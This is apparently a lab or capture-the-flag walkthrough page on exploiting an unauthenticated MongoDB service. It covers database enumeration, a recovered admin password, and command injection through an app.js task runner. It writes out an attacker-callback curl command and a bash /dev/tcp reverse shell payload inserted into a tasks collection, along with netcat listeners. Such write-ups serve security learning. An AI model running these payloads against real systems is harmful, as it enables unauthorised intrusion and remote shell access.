---
icon: database
description: MongoDB unauthenticated access, database enumeration, command injection through app.js, and reverse shell execution.
layout:
  description:
    visible: false
---

# MongoDB - 27017

### MongoDB Enumeration

<figure><img src="../.gitbook/assets/image (2901).png" alt=""><figcaption></figcaption></figure>

Connect to the MongoDB database on port 27017:

```bash
mongo
show dbs
use blog
show tables
db.users.find()
```

<figure><img src="../.gitbook/assets/{441FD16F-EA2F-475A-880B-885A5078D262}.png" alt="" width="563"><figcaption></figcaption></figure>

* user: admin
* password: IppsecSaysPleaseSubscribe

<figure><img src="../.gitbook/assets/{B0D869E1-98AD-45C8-A37A-0CD27A912A0D}.png" alt=""><figcaption></figcaption></figure>

### MongoDB RCE

The `app.js` script executes system commands from MongoDB documents through `doc.cmd`. This is a critical vulnerability because arbitrary commands can be injected and executed.

<figure><img src="../.gitbook/assets/image (843).png" alt=""><figcaption></figcaption></figure>

Confirm command execution through MongoDB.

**Create a local web server**

On the attacking machine, launch a web server to observe the requests:

```bash
python3 -m http.server 80
```

**Insert a test command into the `tasks` collection**

In MongoDB, insert a command that makes an HTTP request to the attacking machine:

```bash
db.tasks.insert({  cmd: "curl http://10.10.14.30"})
```

**Observe requests**

If you see a request in the web server logs, this confirms that the commands are executed.

<figure><img src="../.gitbook/assets/image (844).png" alt=""><figcaption></figcaption></figure>

Set up a reverse shell and listen on port 443:

```bash
nc -nlvp 443
```

#### Launch a reverse shell

**Configure a listener on port 443** On the attacking machine:

```bash
nc -nlvp 443
```

**Insert a reverse shell command**

In MongoDB, insert a command to establish a reverse shell:

```bash
db.tasks.insert({  cmd: "bash -c 'bash -i >&/dev/tcp/10.10.14.30/443 0>&1'"})
```

**Connection successful** Once the command is executed, you get an interactive shell on the target machine under user **tom**.

<figure><img src="../.gitbook/assets/image (845).png" alt=""><figcaption></figcaption></figure>
